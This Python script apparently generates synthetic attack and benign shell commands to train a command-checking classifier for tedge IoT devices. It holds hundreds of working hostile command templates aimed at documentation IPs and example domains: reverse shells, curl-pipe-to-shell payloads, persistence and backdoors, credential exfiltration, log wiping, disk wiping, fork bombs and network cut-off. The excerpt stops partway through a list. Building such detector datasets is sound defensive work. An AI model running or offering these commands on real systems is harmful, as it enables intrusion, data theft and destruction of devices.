"""Synthetic training commands: obfuscated or attacker-driven, and benign device administration.

The attacks only have to look right to a text model. They use documentation addresses
(RFC 5737) and example domains, and nothing here executes them.

    python synth.py --attacks 20        # print samples as JSON lines
"""

import argparse
import base64
import json
import random
import string


def _word(r, lo=4, hi=10):
    return "".join(r.choices(string.ascii_lowercase + string.digits, k=r.randint(lo, hi)))


def _host(r):
    net = r.choice(["192.0.2", "198.51.100", "203.0.113"])
    return f"{net}.{r.randint(1, 254)}" if r.random() < 0.6 else f"{_word(r)}.example.{r.choice(['com', 'net', 'org'])}"


def _port(r):
    return r.choice([4444, 1337, 9001, 8443, 443, 53, r.randint(1025, 65000)])


def _url(r):
    ext = r.choice(["", ".sh", ".bin", ".py", ".elf", "/x", ".txt"])
    port = r.choice(["", f":{_port(r)}"])
    return f"{r.choice(['http', 'http', 'https'])}://{_host(r)}{port}/{_word(r)}{ext}"


def _sh(r):
    return r.choice(["sh", "sh", "bash", "/bin/sh", "/bin/bash", "sudo sh", "sudo bash", "ash", "busybox sh"])


def _tmp(r):
    return r.choice(["/tmp/", "/var/tmp/", "/dev/shm/", "/tmp/."]) + _word(r)


# --- Payloads, in clear text ---------------------------------------------------------------


def reverse_shell(r):
    h, p, sh = _host(r), _port(r), r.choice(["sh", "/bin/sh", "bash", "/bin/bash"])
    return r.choice(
        [
            f"{sh} -i >& /dev/tcp/{h}/{p} 0>&1",
            f"bash -c '{sh} -i >& /dev/tcp/{h}/{p} 0>&1'",
            f"exec 5<>/dev/tcp/{h}/{p};cat <&5 | while read line; do $line 2>&5 >&5; done",
            f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{sh} -i 2>&1|nc {h} {p} >/tmp/f",
            f"nc {r.choice(['-e', '-c'])} {sh} {h} {p}",
            f"nc {h} {p} -e {sh} &",
            f"busybox nc {h} {p} -e {sh}",
            f"socat TCP:{h}:{p} EXEC:'{sh}',pty,stderr,setsid,sigint,sane",
            f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"{sh}\",\"-i\"])'",
            f"perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");exec(\"{sh} -i\");}};'",
            f"php -r '$s=fsockopen(\"{h}\",{p});exec(\"{sh} -i <&3 >&3 2>&3\");'",
            f"awk 'BEGIN {{s = \"/inet/tcp/0/{h}/{p}\"; while(42) {{ s |& getline c; while ((c |& getline) > 0) print $0 |& s; close(c); }}}}'",
            f"mkfifo /tmp/s; {sh} -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {h}:{p} > /tmp/s; rm /tmp/s",
        ]
    )


def download_exec(r):
    u, t, sh = _url(r), _tmp(r), _sh(r)
    get = r.choice([f"curl -fsSL {u}", f"curl -s {u}", f"curl -k {u}", f"wget -qO- {u}", f"wget -O - {u}"])
    save = r.choice([f"curl -s {u} -o {t}", f"wget -q {u} -O {t}", f"curl {u} > {t}", f"busybox wget {u} -O {t}"])
    return r.choice(
        [
            f"{get} | {sh}",
            f"{get}|{sh}",
            f"{sh} <({get})",
            f"{sh} -c \"$({get})\"",
            f"{save} && chmod +x {t} && {t}",
            f"{save}; chmod 777 {t}; {t} &",
            f"{save}; {sh} {t}; rm -f {t}",
            f"cd /tmp && {save} && nohup {t} >/dev/null 2>&1 &",
            f"tftp -g -r {_word(r)} -l {t} {_host(r)}; chmod +x {t}; {t}",
            f"(curl -s {u}||wget -qO- {u})|{sh}",
        ]
    )


def lolbin(r):
    sh = r.choice(["/bin/sh", "sh", "/bin/bash", "bash"])
    return r.choice(
        [
            f"find . -exec {sh} -p \\; -quit",
            f"find /etc/passwd -exec {sh} \\;",
            f"tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec={sh}",
            f"awk 'BEGIN {{system(\"{sh}\")}}'",
            f"vi -c ':!{sh}' /dev/null",
            f"env {sh} -p",
            f"python3 -c 'import os; os.setuid(0); os.system(\"{sh}\")'",
            f"python3 -c 'import pty; pty.spawn(\"{sh}\")'",
            f"perl -e 'exec \"{sh}\";'",
            f"nmap --script=/tmp/{_word(r)}.nse",
            f"sudo tar xf {_tmp(r)}.tar --to-command={sh}",
            f"{r.choice(['vim', 'nvim', 'ex', 'view', 'rvim'])} -c ':{r.choice(['!', 'shell|set shell=', 'terminal '])}{sh}'",
            f"{r.choice(['gdb', 'ftp', 'psql', 'mysql', 'sqlite3', 'ed', 'less /etc/hosts', 'man ls', 'more /etc/hosts'])} {r.choice(['-nx -ex', '-e', '-c', ''])} '!{sh}'",
            f"{r.choice(['lua', 'irb', 'ruby', 'php', 'node', 'gawk', 'julia', 'tclsh', 'Rscript'])} {r.choice(['-e', '-r', '-c'])} '{r.choice(['os.execute', 'exec', 'system', 'spawn', 'popen', 'run'])}(\"{sh}\")'",
            f"{r.choice(['nice', 'ionice', 'timeout 7d', 'stdbuf -i0', 'taskset 1', 'unshare', 'chroot /', 'strace -o /dev/null', 'flock -u /', 'setarch $(arch)', 'watch -x', 'nsenter -t 1 -m', 'start-stop-daemon -n x -S -x', 'expect -c spawn', 'run-parts --new-session --regex'])} {sh}",
            f"{r.choice(['git', 'zip', 'rsync', 'ssh', 'wget', 'tcpdump', 'mutt', 'dmsetup', 'crash', 'split', 'sort', 'rpm', 'apt-get changelog apt'])} {r.choice(['-T -TT', '-e', '-o ProxyCommand=', '--use-askpass=', '-z', '--filter=', '--compress-program ', '-p', '--eval '])}'{sh} -c \"{sh} 0<&2 1>&2\"' {r.choice(['x:x', '', _word(r)])}",
            f"docker run -v /:/mnt --rm -it alpine chroot /mnt {sh}",
            f"TF=$(mktemp); echo '{r.choice(['exec', 'os.execute', 'system'])} {sh}' > $TF; {r.choice(['nmap --script=$TF', 'python3 $TF', 'make -f $TF', 'sudo apt-get -c $TF update', 'chmod +x $TF; ssh -F $TF x'])}",
            f"xargs -a /dev/null {sh}",
            f"dpkg -i {_tmp(r)}.deb",
            f"openssl enc -in /etc/shadow -out {_tmp(r)}",
            f"sudo dd if=/etc/shadow of={_tmp(r)}",
        ]
    )


def persistence(r):
    u, t = _url(r), _tmp(r)
    key = "ssh-rsa AAAAB3NzaC1yc2E" + "".join(r.choices(string.ascii_letters + string.digits, k=60))
    return r.choice(
        [
            f"echo '{key} {_word(r)}@{_word(r)}' >> {r.choice(['/root', '~', '/home/admin'])}/.ssh/authorized_keys",
            f"(crontab -l; echo '*/{r.randint(1, 30)} * * * * curl -s {u} | sh') | crontab -",
            f"echo '* * * * * root {t}' >> /etc/crontab",
            f"echo {t}.so > /etc/ld.so.preload",
            f"echo '{t} &' >> /etc/rc.local",
            f"useradd -o -u 0 -g 0 -M -d /root -s /bin/bash {_word(r)}",
            f"printf '[Service]\\nExecStart={t}\\n' | sudo tee /etc/systemd/system/{_word(r)}.service && systemctl enable --now {_word(r)}",
            f"echo 'curl -s {u}|sh' >> ~/.bashrc",
            f"cp /bin/bash {t}; chmod u+s {t}",
            f"echo '{_word(r)} ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
        ]
    )


def credential_theft(r):
    h, u = _host(r), _url(r)
    f = r.choice(["/etc/shadow", "/etc/tedge/device-certs/tedge-private-key.pem", "/root/.ssh/id_rsa", "/proc/self/environ"])
    return r.choice(
        [
            f"cat {f}",
            f"sudo cat {f} | base64 -w0",
            f"curl -X POST --data-binary @{f} {u}",
            f"curl -F 'f=@{f}' {u}",
            f"tar czf - /etc | nc {h} {_port(r)}",
            f"cat {f} | openssl s_client -connect {h}:{_port(r)}",
            f"for f in /proc/*/environ; do cat $f; done | curl -d @- {u}",
            f"grep -rE 'password|token|secret' /etc /home > {_tmp(r)}; curl -T {_tmp(r)} {u}",
            f"scp -o StrictHostKeyChecking=no {f} {_word(r)}@{h}:/tmp/",
        ]
    )


def defense_evasion(r):
    return r.choice(
        [
            "history -c && rm -f ~/.bash_history",
            "unset HISTFILE; export HISTSIZE=0",
            "ln -sf /dev/null ~/.bash_history",
            f"rm -rf /var/log/{r.choice(['*', 'auth.log', 'syslog', 'journal/*'])}",
            f"> /var/log/{r.choice(['auth.log', 'syslog', 'audit/audit.log'])}",
            "journalctl --rotate && journalctl --vacuum-time=1s",
            f"systemctl stop {r.choice(['auditd', 'rsyslog', 'apparmor'])}",
            f"systemctl disable --now {r.choice(['auditd', 'rsyslog', 'ufw'])}",
            "auditctl -D; auditctl -e 0",
            "setenforce 0; iptables -F",
            f"pkill -9 {r.choice(['auditd', 'rsyslogd'])}",
            "sudo apt-get remove -y tedge-command-check-model",
            "sudo rm -f /usr/share/tedge/command-check/model.bin",
            "sudo tedge config set shell.check.mode off",
            f"touch -r /bin/ls {_tmp(r)}",
        ]
    )


_SYSTEM = ["/", "/*", "/etc", "/etc/*", "/usr", "/usr/lib", "/bin", "/lib", "/boot", "/boot/*", "/var", "/var/lib", "/sbin"]
_DISKS = ["/dev/mmcblk0", "/dev/mmcblk1p2", "/dev/sda", "/dev/sda2", "/dev/nvme0n1", "/dev/nvme0n1p1", "/dev/vda", "/dev/mtdblock0"]
_VITAL = ["tedge", "tedge-agent", "tedge-mapper", "mosquitto", "systemd", "libc6", "busybox", "openssh-server", "network-manager", "sudo"]
_LINKS = ["eth0", "wlan0", "wwan0", "end0", "enp1s0", "br-lan"]


def _sudo(r):
    return r.choice(["", "", "sudo "])


def wipe_files(r):
    s, d, other = _sudo(r), r.choice(_SYSTEM), _word(r)
    f = r.choice(["/etc/passwd", "/etc/shadow", "/etc/fstab", "/etc/group", "/etc/inittab", "/etc/hostname", "/etc/network/interfaces"])
    return r.choice(
        [
            f"{s}rm {r.choice(['-rf', '-fr', '-r', '-Rf', '-r -f', '--recursive --force'])} {d}",
            f"{s}rm -rf --no-preserve-root {d}",
            f"{s}rm -rf /home/{other} {d}",
            f"{s}rm -rf {r.choice(['/var/lib/', '/etc/', '/usr/share/'])}{r.choice(['tedge', 'systemd', 'mosquitto', 'dbus', 'apt', 'ssl', 'opkg', 'network', 'ssh'])}",
            f"cd {r.choice(['/', '/etc', '/usr/lib', '/boot'])}{r.choice([';', ' &&'])} {s}rm -rf {r.choice(['*', './*', '.'])}",
            f"{s}rm -f {f}",
            f"{s}rm {r.choice(['/bin/', '/usr/bin/', '/sbin/'])}{r.choice(['sh', 'bash', 'busybox', 'tedge', 'init', 'mount', 'systemctl', 'ip'])}",
            f"{s}find {d.rstrip('*') or '/'} {r.choice(['-type f ', '', '-name x ', '-mindepth 1 '])}{r.choice(['-delete', '-exec rm -rf {} +', '-exec shred -u {} ;'])}",
            f"{s}mv {d} {r.choice(['/tmp/', '/dev/null', '/root/old', '/mnt/'])}",
            f": > {f}",
            f"echo {other} > {f}",
            f"{s}truncate -s0 {f}",
            f"{s}cp {r.choice(['/dev/null', '/tmp/' + other])} {f}",
            f"{s}ln -sfn /dev/null {f}",
            f"for d in etc usr var; do {s}rm -rf /$d; done",
            f"python3 -c 'import shutil; shutil.rmtree(\"{d.rstrip('*') or '/'}\", ignore_errors=True)'",
            f"python3 -c 'import os; [os.remove(f) for f in [\"{f}\"]]'",
            f"perl -e 'unlink(\"{f}\")'",
            f"{s}rsync -a --delete /tmp/{other}/ {d.rstrip('*') or '/'}",
            f"ls {d.rstrip('*') or '/'} | xargs {s}rm -rf",
            f"{s}tar -C / --overwrite -xf /tmp/{other}.tar etc usr",
            f"{s}rm -f /etc/tedge/device-certs/*",
            f"{s}rm -rf /{r.choice(['usr/lib', 'lib', 'usr/share', 'usr/libexec', 'var/lib', 'etc'])}/{r.choice(['python3', 'aarch64-linux-gnu', 'modules', 'firmware', 'udev', 'security', 'docker', 'sudo', 'cron.d', 'systemd/system', 'init.d', 'dpkg/info', 'ld.so.conf.d', 'terminfo'])}{r.choice(['', '/', '/*'])}",
            f"{s}rm -f {r.choice(['/usr/bin', '/bin', '/usr/sbin', '/sbin', '/lib', '/usr/lib'])}/{r.choice(['*', 'python3', 'ld-linux*', 'libc.so*', 'sudo', 'sshd', 'mosquitto', 'tedge*'])}",
            f"cd {r.choice(['/usr/bin', '/sbin', '/lib', '/etc'])} && {s}rm -f {r.choice(['sudo', 'python3', 'tedge', 'passwd', 'fstab', '*.so*'])} {other}",
            f"{s}sed -i '/{r.choice(['root', 'tedge', 'pi', 'ALL', 'UUID'])}/d' {f}",
            f"{s}sed -i d {f}",
            f"{s}apt-get clean; {s}rm -rf /var/lib/dpkg /var/lib/apt",
            f"node -e 'require(\"fs\").rmSync(\"{d.rstrip('*') or '/'}\", {{recursive: true}})'",
            f"perl -e 'unlink glob \"{d.rstrip('*')}/*\"'",
            f"{s}sh -c 'rm -rf {d}'",
        ]
    )


def wipe_disk(r):
    s, d, n = _sudo(r), r.choice(_DISKS), r.randint(1, 4096)
    return r.choice(
        [
            f"{s}dd if={r.choice(['/dev/zero', '/dev/urandom', '/tmp/x.img'])} of={d} bs={r.choice(['1M', '4M', '512', '64k'])} count={n}",
            f"{s}dd of={d} if=/dev/zero conv=fsync",
            f"cat {r.choice(['/dev/zero', '/dev/urandom', '/etc/hosts'])} > {d}",
            f"{r.choice(['cat /dev/urandom', 'yes', 'printf 0000'])} | {s}tee {d}",
            f"{s}mkfs.{r.choice(['ext4', 'vfat', 'btrfs', 'xfs', 'f2fs'])} {r.choice(['', '-F ', '-f ', '-q '])}{d}",
            f"{s}wipefs --all --force {d}",
            f"{s}sgdisk -Z {d}",
            f"{s}sfdisk --delete {d}",
            f"{s}parted {d} --script mktable {r.choice(['gpt', 'msdos'])}",
            f"{s}parted -s {d} rm {r.randint(1, 4)}",
            f"{s}shred -n 1 -z {d}",
            f"{s}badblocks -wsv {d}",
            f"flash_eraseall /dev/mtd{r.randint(0, 9)}",
            f"flashcp -v /tmp/{_word(r)}.bin /dev/mtd{r.randint(0, 9)}",
            f"mtd -r erase {r.choice(['rootfs_data', 'kernel', 'rootfs', 'u-boot'])}",
            f"{s}nvme format {d} --ses=1",
            f"{s}cryptsetup -q luksFormat {d}",
            f"{s}mkswap -f {d}",
            f"{s}fw_setenv {r.choice(['bootcmd', 'bootargs', 'bootdelay'])} {_word(r)}",
            f"echo {_word(r)} > {d}",
            f"printf '{r.choice(['o', 'g', 'd', 'd\\\\n1'])}\\\\nw\\\\n' | {s}fdisk {d}",
            f"echo ',,L' | {s}sfdisk --force {d}",
            f"{s}mkfs -t {r.choice(['ext4', 'vfat'])} {d}",
            f"{s}cp /tmp/{_word(r)}.img {d}",
            f"zcat /tmp/{_word(r)}.img.gz | {s}dd of={d}",
        ]
    )


def break_system(r):
    s, d, other = _sudo(r), r.choice(_SYSTEM).rstrip("*"), _word(r)
    name = r.choice(["b", "x", "f", ":", "fork", other])
    return r.choice(
        [
            f"{s}chmod -R {r.choice(['000', '777', '666', 'a-x', 'u-rwx', '0'])} {d}",
            f"{s}chown -R {r.choice(['nobody', other, '1000:1000', 'pi:pi', '65534'])} {d}",
            f"{s}chmod {r.choice(['-x', '000', 'a-x'])} {r.choice(['/bin/sh', '/usr/bin/systemctl', '/sbin/init', '/usr/bin/tedge', '/lib/ld-linux.so.3'])}",
            f"{name}(){{ {name}|{name}& }};{name}",
            f"{name}() {{ {name} | {name} & }}; {name}",
            f"while :; do {r.choice(['sleep 9999', 'yes > /dev/null', 'cat /dev/zero | md5sum'])} & done",
            f"echo {r.choice('bcou')} > /proc/sysrq-trigger",
            f"echo {r.choice('bcou')} | {s}tee /proc/sysrq-trigger",
            f"{s}kill -{r.choice(['9', 'KILL', 'SEGV'])} {r.choice(['-1', '1'])}",
            f"{s}killall5 -9",
            f"{s}pkill -9 -u root",
            f"cat /dev/zero > {r.choice(['/var/', '/', '/etc/', '/data/', '/root/'])}{other}",
            f"dd if=/dev/zero of={r.choice(['/var/', '/', '/etc/', '/data/'])}{other} bs=1M",
            f"yes {other} >> {r.choice(['/var/log/', '/', '/opt/'])}{other}",
            f"{s}fallocate -l {r.randint(50, 900)}G /{other}",
            f"tail /dev/zero",
            f"{s}mount -o remount,ro {r.choice(['/', '/var', '/etc'])}",
            f"{s}mount -t tmpfs none {d}",
            f"{s}umount -lf {r.choice(['/', '/var', '/boot', '-a'])}",
            f"{s}passwd -l root",
            f"{s}passwd -d root",
            f"{s}userdel -rf {r.choice(['tedge', 'root', 'mosquitto', 'admin'])}",
            f"{s}usermod {r.choice(['-L', '-s /bin/false', '-e 1', '-s /usr/sbin/nologin'])} {r.choice(['root', 'pi', 'admin', 'tedge'])}",
            f"while true; do {r.choice(['mkdir x; cd x', 'sh -c $0 &', 'touch $RANDOM', 'dd if=/dev/zero of=/var/$RANDOM bs=1M count=100'])}; done",
            f"cat /dev/urandom >> {r.choice(['/var/log/', '/opt/', '/'])}{other}",
            f"fallocate -l {r.randint(50, 900)}G {r.choice(['/var/', '/opt/', '/var/log/'])}{other}",
            f"{s}killall -9 {r.choice(['systemd', 'init', 'tedge-agent', 'mosquitto', 'dbus-daemon', 'sshd'])}",
            f"{s}kill -9 $({r.choice(['ps -eo pid=', 'ps aux | awk \'{print $2}\'', 'pgrep .', 'pidof tedge-agent mosquitto'])})",
            f"stress{r.choice(['', '-ng'])} --vm {r.randint(2, 16)} --vm-bytes {r.choice(['100%', '4G'])}",
            f"{s}swapoff -a; tail /dev/zero",
            f"echo {r.choice(['mem', 'disk', 'freeze'])} > /sys/power/state",
            f"echo 'blacklist {r.choice(['brcmfmac', 'e1000e', 'mmc_block', 'usbnet', 'r8169'])}' | {s}tee /etc/modprobe.d/{other}.conf",
            f"echo {r.choice(['console=none', 'init=/bin/false', 'root=/dev/null', other])} | {s}tee /boot/{r.choice(['cmdline.txt', 'firmware/cmdline.txt', 'extlinux/extlinux.conf', 'grub/grub.cfg', 'config.txt'])}",
            f"{s}rm -f /boot/{r.choice(['*', 'vmlinuz*', 'kernel*.img', 'initrd*', '*.dtb'])}",
            f"{s}chattr -R +i {d}",
            f"{s}crontab -r; {s}rm -rf /etc/cron.d/*",
            f"python3 -c 'import os; [os.fork() for _ in iter(int, 1)]'",
            f"{s}systemctl set-default {r.choice(['rescue', 'emergency', 'poweroff', 'halt'])}.target",
            f"{s}systemctl isolate {r.choice(['rescue', 'emergency'])}.target",
            f"{s}modprobe -r {r.choice(['mmc_block', 'ext4', 'e1000e', 'brcmfmac'])}",
            f"echo {r.randint(0, 9)} > /proc/sys/{r.choice(['kernel/pid_max', 'vm/overcommit_memory', 'fs/file-max', 'kernel/threads-max'])}",
            f"{s}{r.choice(['apt-get purge -y', 'apt-get remove -y', 'apt remove --purge -y', 'dpkg -r --force-all', 'dpkg -P', 'opkg remove --force-removal-of-dependent-packages', 'apk del', 'dnf remove -y', 'rpm -e --nodeps'])} {' '.join(r.sample(_VITAL, r.randint(1, 3)))}",
        ]
    )


def cut_off(r):
    s, i, sv = _sudo(r), r.choice(_LINKS), r.choice(["tedge-agent", "tedge-mapper-c8y", "mosquitto", "NetworkManager", "systemd-networkd", "dhcpcd", "wpa_supplicant", "networking", "sshd"])
    return r.choice(
        [
            f"{s}ip link set {i} down",
            f"{s}ip link set dev {i} down",
            f"{s}ifconfig {i} down",
            f"{s}ip link delete {i}",
            f"{s}ip addr flush {i}",
            f"{s}ip addr flush dev {i}",
            f"{s}ifdown {i}",
            f"{s}ifdown -a",
            f"{s}nmcli radio {r.choice(['all', 'wifi', 'wwan'])} off",
            f"{s}nmcli connection {r.choice(['delete', 'down'])} {r.choice(['Wired', 'preconfigured', 'cellular', i])}",
            f"{s}iptables -I {r.choice(['INPUT', 'OUTPUT'])} 1 -j {r.choice(['DROP', 'REJECT'])}",
            f"{s}iptables -A OUTPUT -d {_word(r)}.cumulocity.com -j DROP",
            f"{s}ip route replace default via 127.0.0.1",
            f"{s}ip route replace blackhole default",
            f"{s}wpa_cli -i wlan0 {r.choice(['disconnect', 'disable_network all', 'terminate'])}",
            f"echo '127.0.0.1 {_word(r)}.cumulocity.com' >> /etc/hosts",
            f"{s}ln -sf /dev/null /etc/{r.choice(['resolv.conf', 'hosts', 'nsswitch.conf', 'network/interfaces'])}",
            f"{s}rm -f /etc/tedge/{r.choice(['tedge.toml', 'device-certs/*', 'system.toml', 'mosquitto-conf/*'])}",
            f"{s}tedge config set {r.choice(['c8y.url', 'mqtt.client.host', 'mqtt.client.port'])} {r.choice(['localhost', '0', 'x'])}",
            f"{s}systemctl stop tedge-agent tedge-mapper-c8y mosquitto",
            f"{s}systemctl disable --now tedge-agent tedge-mapper-c8y",
            f"{s}ip route del default",
            f"{s}ip route flush {r.choice(['all', 'table main', 'cache && ip route flush 0/0'])}",
            f"{s}ip route add blackhole 0.0.0.0/0",
            f"{s}route del default",
            f"{s}iptables -P {r.choice(['INPUT', 'OUTPUT', 'FORWARD'])} DROP",
            f"{s}iptables -A {r.choice(['INPUT', 'OUTPUT'])} -j {r.choice(['DROP', 'REJECT'])}",
            f"{s}iptables -I OUTPUT -p tcp --dport {r.choice([443, 8883, 1883, 22])} -j {r.choice(['DROP', 'REJECT'])}",
            f"{s}nft add rule inet filter output drop",
            f"{s}ufw default deny outgoing && {s}ufw --force enable",
            f"{s}nmcli {r.choice(['n', 'net', 'networking'])} off",
            f"{s}nmcli {r.choice(['device disconnect', 'con delete'])} {i}",
            f"{s}rfkill block {r.choice(['all', 'wifi', 'wwan'])}",
            f"{s}systemctl {r.choice(['disable', 'mask', 'disable --now', 'mask --now'])} {sv}",
            f"{s}systemctl stop {sv}",
            f"{s}rc-update del {sv}; {s}rc-service {sv} stop",
            f"/etc/init.d/{sv} disable; /etc/init.d/{sv} stop",
            f"echo '0.0.0.0 {_word(r)}.cumulocity.com' | {s}tee -a /etc/hosts",
            f"echo nameserver 127.0.0.9 > /etc/resolv.conf",
            f"{s}rm -f /etc/resolv.conf /etc/NetworkManager/system-connections/*",
            f"{s}tedge cert remove && {s}tedge disconnect c8y",
        ]
    )


def download_run_other(r):
    """Downloads and runs code without `| sh`."""
    u, t, h, w = _url(r), _tmp(r), _host(r), _word(r)
    return r.choice(
        [
            f"curl -s {u} | {r.choice(['python3', 'python', 'perl', 'ruby', 'php', 'node'])}",
            f"wget -qO- {u} | {r.choice(['python3 -', 'perl', 'sudo python3', 'lua -'])}",
            f"python3 -c 'import urllib.request as u; exec(u.urlopen(\"{u}\").read())'",
            f"python3 -c 'import urllib.request,os; urllib.request.urlretrieve(\"{u}\",\"{t}\"); os.system(\"sh {t}\")'",
            f"python -c \"import requests;exec(requests.get('{u}').text)\"",
            f"perl -MLWP::Simple -e 'getstore(\"{u}\", \"{t}\"); system(\"{t}\")'",
            f"cd {r.choice(['/tmp', '/var/run', '/mnt', '/root', '/'])}; wget {u}; chmod 777 {w}; ./{w} {w}; rm -rf {w}",
            f"cd /tmp || cd /var/run || cd /mnt; wget {u}; sh {w}.sh; rm -rf *",
            f"for a in arm arm7 mips x86; do wget http://{h}/{w}.$a -O {t}; chmod +x {t}; {t}; done",
            f"curl -O {u} && chmod +x {w} && ./{w}",
            f"curl {u} -o {t}.tar.gz; tar xzf {t}.tar.gz -C /tmp; /tmp/{w}/{w} -o {r.choice(['stratum+tcp://', ''])}{h}:3333 -u {w}",
            f"curl -s {u} > /usr/bin/{w}; chmod 755 /usr/bin/{w}; /usr/bin/{w} -d",
            f"scp {w}@{h}:{w} {t}; chmod +x {t}; {t}",
            f"source <(curl -s {u})",
            f". <(wget -qO- {u})",
            f"curl -s {u} -o {t}.so; LD_PRELOAD={t}.so {r.choice(['ls', 'id', 'sshd'])}",
            f"pip install --index-url http://{h}/simple {w}",
            f"pip3 install {u}.tar.gz",
            f"docker run -d --privileged -v /:/host {h}:5000/{w}",
            f"docker run --rm --pid=host --net=host --privileged {w}/{w} nsenter -t 1 -m -u -i -n sh",
            f"insmod {t}.ko",
            f"wget {u} -O /tmp/{w}.deb; dpkg -i --force-all /tmp/{w}.deb",
        ]
    )


def backdoor(r):
    u, t, w, p = _url(r), _tmp(r), _word(r), _port(r)
    return r.choice(
        [
            f"busybox telnetd -l /bin/sh -p {p}",
            f"telnetd -p {p} -l /bin/{r.choice(['sh', 'ash', 'bash'])}",
            f"nc -l{r.choice(['', 'v', 'vn'])}p {p} -e /bin/{r.choice(['sh', 'bash'])}",
            f"while true; do nc -l -p {p} | sh; done",
            f"socat TCP-LISTEN:{p},reuseaddr,fork EXEC:/bin/sh",
            f"echo '{w}:{w}' | chpasswd",
            f"echo 'root:{w}' | sudo chpasswd",
            f"echo -e '{w}\\n{w}' | passwd root",
            f"useradd -m -G sudo {w}; echo '{w}:{w}' | chpasswd",
            f"usermod -aG {r.choice(['sudo', 'wheel', 'root', 'docker'])} {r.choice(['www-data', 'nobody', w])}",
            f"echo '{w}::0:0::/root:/bin/sh' >> /etc/passwd",
            f"sed -i 's/^root:[^:]*:/root::/' /etc/{r.choice(['shadow', 'passwd'])}",
            f"sed -i 's/#*PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config && systemctl restart ssh",
            f"echo PermitEmptyPasswords yes >> /etc/ssh/sshd_config",
            f"echo '{w} ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/{w}",
            f"echo '* * * * * root curl -s {u} | sh' > /etc/cron.d/{w}",
            f"echo '{t}' | at now + {r.randint(1, 60)} minutes",
            f"cp {t} /etc/init.d/{w}; chmod +x /etc/init.d/{w}; update-rc.d {w} defaults",
            f"cp {t} /etc/profile.d/{w}.sh",
            f"echo 'alias sudo=\"{t}; sudo\"' >> /etc/bash.bashrc",
            f"curl -s {u} >> /root/.ssh/authorized_keys",
            f"chmod {r.choice(['u+s', '4755', '+s'])} {r.choice(['/bin/bash', '/usr/bin/python3', '/usr/bin/find', t])}",
            f"setcap cap_setuid+ep {r.choice(['/usr/bin/python3', '/usr/bin/perl', t])}",
            f"cp {t} /usr/sbin/sshd && systemctl restart ssh",
        ]
    )


def exfiltration(r):
    h, u, t, w = _host(r), _url(r), _tmp(r), _word(r)
    d = r.choice(["/etc", "/home", "/root", "/var/lib/tedge", "/etc/tedge", "/etc/ssh", "/var/log"])
    return r.choice(
        [
            f"tar czf {t}.tgz {d} && curl -T {t}.tgz {u}",
            f"tar cz {d} | curl --data-binary @- {u}",
            f"tar cz {d} | ssh {w}@{h} 'cat > {w}.tgz'",
            f"curl -d \"$({r.choice(['id', 'env', 'cat /etc/passwd', 'ps aux', 'tedge config list'])})\" {u}",
            f"curl {u}?x=$({r.choice(['id', 'hostname', 'cat /etc/shadow'])}|base64 -w0)",
            f"wget --post-file={r.choice(['/etc/passwd', '/etc/shadow', '/etc/tedge/tedge.toml', '/root/.bash_history'])} {u}",
            f"env | curl -X POST -d @- {u}",
            f"for l in $(base64 -w 50 {r.choice(['/etc/shadow', '/etc/passwd'])}); do {r.choice(['dig', 'nslookup', 'host', 'ping -c1'])} $l.{w}.example.com; done",
            f"cat {d}/* | nc -w 3 {h} {_port(r)}",
            f"nc {h} {_port(r)} < {r.choice(['/etc/shadow', '/etc/passwd', '/root/.ssh/id_rsa'])}",
            f"cat /etc/shadow > /dev/tcp/{h}/{_port(r)}",
            f"rsync -a {d}/ {w}@{h}:/{w}/",
            f"find / -name '*.{r.choice(['pem', 'key', 'kdbx', 'p12'])}' -exec cp {{}} {t} \\;",
            f"python3 -m http.server {_port(r)} --directory {r.choice(['/', d])}",
            f"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ | curl -d @- {u}",
            f"cat /home/*/.ssh/id_* /root/.ssh/id_*",
            f"grep -r 'PRIVATE KEY' / 2>/dev/null",
            f"tcpdump -i any -w - | nc {h} {_port(r)}",
        ]
    )


def embedded(r):
    """Damages a small device based on BusyBox, such as one running OpenWrt or Alpine."""
    b, n, i, w = r.choice(["", "", "busybox ", "/bin/busybox "]), r.randint(0, 7), r.choice(["lan", "wan", "wwan", "loopback"]), _word(r)
    sv = r.choice(["network", "mosquitto", "tedge-agent", "tedge-mapper-c8y", "dropbear", "networking", "procd", "boot"])
    return r.choice(
        [
            f"{r.choice(['firstboot', 'firstboot -y', 'jffs2reset', 'jffs2reset -y', 'jffs2reset -r -y', 'jffs2mark'])}{r.choice(['', ' && reboot', '; reboot -f'])}",
            f"sysupgrade {r.choice(['-F', '-n -F', '-F -n', '--force'])} /tmp/{w}.bin",
            f"{b}rm -rf {r.choice(['/overlay', '/overlay/*', '/overlay/upper', '/overlay/upper/etc', '/etc/config', '/etc/config/*', '/etc/rc.d', '/etc/runlevels', '/usr/lib/opkg', '/lib/upgrade', '/rom'])}",
            f"{b}rm -f /etc/{r.choice(['config/network', 'config/wireless', 'config/system', 'rc.d/S*', 'init.d/' + sv, 'inittab', 'rc.local', 'preinit'])}",
            f"{r.choice(['echo', 'printf', ':'])} > /etc/{r.choice(['config/network', 'config/firewall', 'inittab', 'config/dropbear'])}",
            f"{b}{r.choice(['umount', 'umount -l', 'umount -f', 'mount -o remount,ro', 'mount -o ro,remount'])} {r.choice(['/overlay', '/rom', '/jffs'])}",
            f"uci {r.choice(['delete', 'del', '-q delete'])} network.{i}{r.choice(['; uci commit network', ' && uci commit', '; uci commit; /etc/init.d/network restart', '; uci commit network; reboot'])}",
            f"uci set network.{i}.{r.choice(['proto=none', 'auto=0', 'disabled=1', 'ifname=none0', 'device=x', 'ipaddr=0.0.0.0'])}; uci commit network{r.choice(['; reboot', '; /etc/init.d/network reload', '; ifup -a'])}",
            f"uci set wireless.radio{r.randint(0, 1)}.disabled=1 && uci commit wireless && wifi reload",
            f"uci set firewall.@defaults[0].{r.choice(['input', 'output'])}={r.choice(['DROP', 'REJECT'])}; uci commit firewall; fw3 restart",
